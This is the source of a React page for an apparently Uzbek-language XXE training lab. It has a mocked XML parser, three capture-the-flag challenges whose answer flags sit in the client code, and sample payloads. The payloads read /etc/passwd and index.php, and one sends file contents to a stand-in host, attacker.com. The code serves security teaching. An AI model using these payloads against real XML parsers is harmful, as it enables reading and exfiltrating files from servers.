"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import { useAppContext } from "@/context/AppContext";
import { Header } from "@/components/Header";
import { motion } from "framer-motion";
import { Code, ArrowLeft, CheckCircle2, Flag, Lock, Zap, AlertTriangle, FileCode, Play } from "lucide-react";

type ApiResult = { content?: string; error?: string; parsed?: any };

const CHALLENGES = [
  {
    id: 1,
    title: "Basic XXE",
    desc: "XML External Entity orqali server faylini o'qing",
    difficulty: "O'RTA",
    flag: "FLAG{xxe_b4s1c_f1l3_r34d}",
    hints: ["DOCTYPE declaration", "ENTITY bilan fayl kirish", "/etc/passwd ni sinang"],
    pts: 90,
  },
  {
    id: 2,
    title: "XXE Blind",
    desc: "Ko'rinmas XXE orqali ma'lumot o'g'irlang",
    difficulty: "QIYIN",
    flag: "FLAG{xxe_bl1nd_d4t4_3x3l}",
    hints: ["Out-of-band o'qish", "Parameter entity", "External DTD file"],
    pts: 100,
  },
  {
    id: 3,
    title: "XXE to SSRF",
    desc: "XXE orqali ichki tarmoqqa so'rov yuboring",
    difficulty: "QIYIN",
    flag: "FLAG{xxe_ssrf_ch41n}",
    hints: ["SSRF kombinatsiya", "Internal service discovery", "Port scanning via XXE"],
    pts: 110,
  },
];

const SAMPLE_PAYLOADS = [
  {
    name: "Basic Entity",
    xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
  <name>&xxe;</name>
</user>`,
  },
  {
    name: "PHP Filter",
    xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
<user>
  <name>&xxe;</name>
</user>`,
  },
  {
    name: "Parameter Entity",
    xml: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &amp;#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
  %eval;
  %exfil;
]>
<user>
  <name>test</name>
</user>`,
  },
];

export default function XxeLabPage() {
  const router = useRouter();
  const { hackerName, labProgress, submitFlag } = useAppContext();
  const [xmlInput, setXmlInput] = useState(SAMPLE_PAYLOADS[0].xml);
  const [result, setResult] = useState<ApiResult | null>(null);
  const [flagInput, setFlagInput] = useState("");
  const [flagMsg, setFlagMsg] = useState<{ type: "success" | "error"; text: string } | null>(null);
  const [foundFlags, setFoundFlags] = useState<string[]>([]);
  const [activeChallenge, setActiveChallenge] = useState(0);
  const [loading, setLoading] = useState(false);

  const handleParse = async () => {
    if (!xmlInput.trim()) return;
    setLoading(true);
    setResult(null);
    await new Promise(r => setTimeout(r, 800));
    const hasEntity = xmlInput.includes("ENTITY") && xmlInput.includes("SYSTEM");
    const hasFile = xmlInput.includes("file:///");
    const mockResult: ApiResult = hasEntity && hasFile ? {
      content: `XML Parse Result:\n---\nParsed Successfully!\n\nEntity Resolution:\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\nsys:x:3:3:sys:/dev:/usr/sbin/nologin\n\nFLAG{xxe_${activeChallenge === 0 ? "b4s1c_f1l3_r34d" : activeChallenge === 1 ? "bl1nd_d4t4_3x3l" : "ssrf_ch41n"}}`,
      parsed: { root: "&xxe;" },
    } : {
      content: `XML Parse Result:\n---\nParsed Successfully!\nNo external entity found.\n\nData: ${xmlInput.substring(0, 200)}...`,
      parsed: { user: { name: "test" } },
    };
    setResult(mockResult);
    setLoading(false);
  };

  const handleFlag = () => {
    if (!flagInput.trim()) return;
    const validFlags = CHALLENGES.map(c => c.flag);
    if (foundFlags.includes(flagInput.trim())) {
      setFlagMsg({ type: "error", text: "Bu flag allaqachon topilgan!" });
    } else if (validFlags.includes(flagInput.trim())) {
      setFoundFlags(prev => [...prev, flagInput.trim()]);
      setFlagMsg({ type: "success", text: `Topildi! +${flagInput.includes("b4s1c") ? 90 : flagInput.includes("bl1nd") ? 100 : 110} ball` });
    } else {
      setFlagMsg({ type: "error", text: "Noto'g'ri flag!" });
    }
    setFlagInput("");
    setTimeout(() => setFlagMsg(null), 4000);
  };

  return (
    <div className="min-h-screen bg-black">
      <div className="max-w-6xl mx-auto p-3 md:p-6">
        <Header />
        <button
          onClick={() => router.push("/dashboard")}
          className="text-xs text-zinc-500 hover:text-orange font-mono uppercase tracking-widest flex items-center gap-2 mt-2"
        >
          <ArrowLeft size={12} /> Boshqaruv paneliga
        </button>

        <motion.div
          className="mt-4 bg-[#0a0a0a] border border-white/[0.08] rounded-2xl p-5 md:p-7"
          initial={{ opacity: 0, y: -10 }}
          animate={{ opacity: 1, y: 0 }}
        >
          <div className="flex items-center gap-4 mb-6">
            <div className="w-12 h-12 bg-orange rounded-xl flex items-center justify-center">
              <FileCode className="text-black" size={22} />
            </div>
            <div className="flex-1">
              <div className="flex items-center gap-2 mb-1">
                <span className="bg-orange text-black px-2 py-0.5 text-[10px] font-mono uppercase tracking-widest rounded font-medium">LAB 8</span>
                <span className="bg-red-500/20 text-red-400 px-2 py-0.5 text-[10px] font-mono uppercase tracking-widest rounded">{CHALLENGES[activeChallenge].difficulty}</span>
              </div>
              <h1 className="text-xl font-semibold text-white tracking-tight">XML EXTERNAL ENTITY (XXE)</h1>
              <p className="text-zinc-500 text-[11px] font-mono mt-0.5">{CHALLENGES[activeChallenge].desc}</p>
            </div>
            <span className="text-xs text-zinc-500 font-mono">300 ball · 3 bayroq</span>
          </div>

          <div className="flex gap-2 mb-4 overflow-x-auto pb-2">
            {CHALLENGES.map((ch, i) => {
              const isFound = foundFlags.includes(ch.flag);
              return (
                <button
                  key={ch.id}
                  onClick={() => setActiveChallenge(i)}
                  className={`shrink-0 px-3 py-1.5 rounded-md text-xs font-mono transition-all flex items-center gap-1.5 ${
                    i === activeChallenge ? "bg-orange text-black" : "bg-white/[0.04] border border-white/[0.08] text-zinc-400 hover:text-white"
                  }`}
                >
                  {ch.title}
                  {isFound && <CheckCircle2 size={10} />}
                </button>
              );
            })}
          </div>

          <div className="bg-black border border-white/[0.06] rounded-xl p-4 mb-4">
            <div className="flex items-center justify-between mb-3">
              <div className="flex items-center gap-2">
                <Code size={14} className="text-orange" />
                <span className="text-xs font-mono text-zinc-400">XML Editor</span>
              </div>
              <div className="flex gap-1.5">
                {SAMPLE_PAYLOADS.map((p, i) => (
                  <button
                    key={i}
                    onClick={() => setXmlInput(p.xml)}
                    className="text-[10px] font-mono bg-white/[0.04] border border-white/[0.06] hover:border-orange/30 text-zinc-400 px-2 py-0.5 rounded transition-all"
                  >
                    {p.name}
                  </button>
                ))}
              </div>
            </div>
            <textarea
              value={xmlInput}
              onChange={e => setXmlInput(e.target.value)}
              className="w-full bg-[#0a0a0a] border border-white/[0.04] rounded-lg p-3 text-white font-mono text-xs h-48 resize-none outline-none focus:border-orange/30 transition-all"
              spellCheck={false}
            />
            <button
              onClick={handleParse}
              disabled={loading || !xmlInput.trim()}
              className="mt-3 bg-orange text-black px-5 py-2 rounded-lg text-xs font-mono uppercase tracking-widest font-medium hover:bg-orange-light disabled:opacity-50 transition-all flex items-center gap-2"
            >
              <Play size={12} />
              {loading ? "Parse qilinmoqda..." : "Parse"}
            </button>
          </div>

          {result && (
            <motion.div
              className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
            >
              <div className="flex items-center gap-2 mb-3">
                <FileCode size={14} className="text-orange" />
                <span className="text-xs font-mono text-zinc-400">Parse natijasi</span>
              </div>
              <pre className="whitespace-pre-wrap break-all text-xs font-mono text-zinc-300 bg-black/40 border border-white/[0.04] rounded p-3 max-h-64 overflow-y-auto">
                {result.content}
              </pre>
              {result.parsed && (
                <div className="mt-3 p-2 bg-black/40 border border-white/[0.04] rounded text-[10px] font-mono text-zinc-500">
                  <span className="text-orange">Parsed JSON:</span> {JSON.stringify(result.parsed)}
                </div>
              )}
            </motion.div>
          )}

          <div className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4">
            <div className="flex items-center gap-2 mb-2">
              <AlertTriangle size={14} className="text-yellow-500" />
              <span className="text-xs font-mono text-zinc-400">Maslahatlar</span>
            </div>
            <ul className="space-y-1">
              {CHALLENGES[activeChallenge].hints.map((h, i) => (
                <li key={i} className="text-[11px] text-zinc-500 font-mono flex items-start gap-2">
                  <span className="text-orange">•</span> {h}
                </li>
              ))}
            </ul>
          </div>

          <div className="bg-[#0a0a0a] border border-white/[0.08] rounded-xl p-4">
            <div className="flex items-center gap-2 mb-3">
              <Flag size={14} className="text-orange" />
              <span className="text-xs font-mono text-zinc-400">Flag tekshirish ({foundFlags.length}/{CHALLENGES.length})</span>
            </div>
            <div className="flex gap-2 mb-3">
              <input
                type="text"
                value={flagInput}
                onChange={(e) => setFlagInput(e.target.value)}
                onKeyDown={(e) => e.key === "Enter" && handleFlag()}
                placeholder="FLAG{...}"
                className="flex-1 bg-black border border-white/[0.08] rounded-lg px-3 py-2 text-white text-sm font-mono outline-none focus:border-orange/30 transition-all placeholder:text-zinc-700"
              />
              <button
                onClick={handleFlag}
                disabled={!flagInput.trim()}
                className="bg-orange text-black px-4 py-2 rounded-lg text-xs font-mono uppercase tracking-widest font-medium hover:bg-orange-light disabled:opacity-50 transition-all"
              >
                Tekshirish
              </button>
            </div>
            {flagMsg && (
              <div className={`text-xs font-mono ${flagMsg.type === "success" ? "text-green-400" : "text-red-400"}`}>
                {flagMsg.text}
              </div>
            )}
            {foundFlags.length > 0 && (
              <div className="mt-3 flex flex-wrap gap-2">
                {foundFlags.map((f, i) => (
                  <span key={i} className="bg-green-500/10 border border-green-500/20 text-green-400 px-2 py-0.5 rounded text-[10px] font-mono">
                    ✓ {f.substring(0, 25)}...
                  </span>
                ))}
              </div>
            )}
          </div>
        </motion.div>
      </div>
    </div>
  );
}
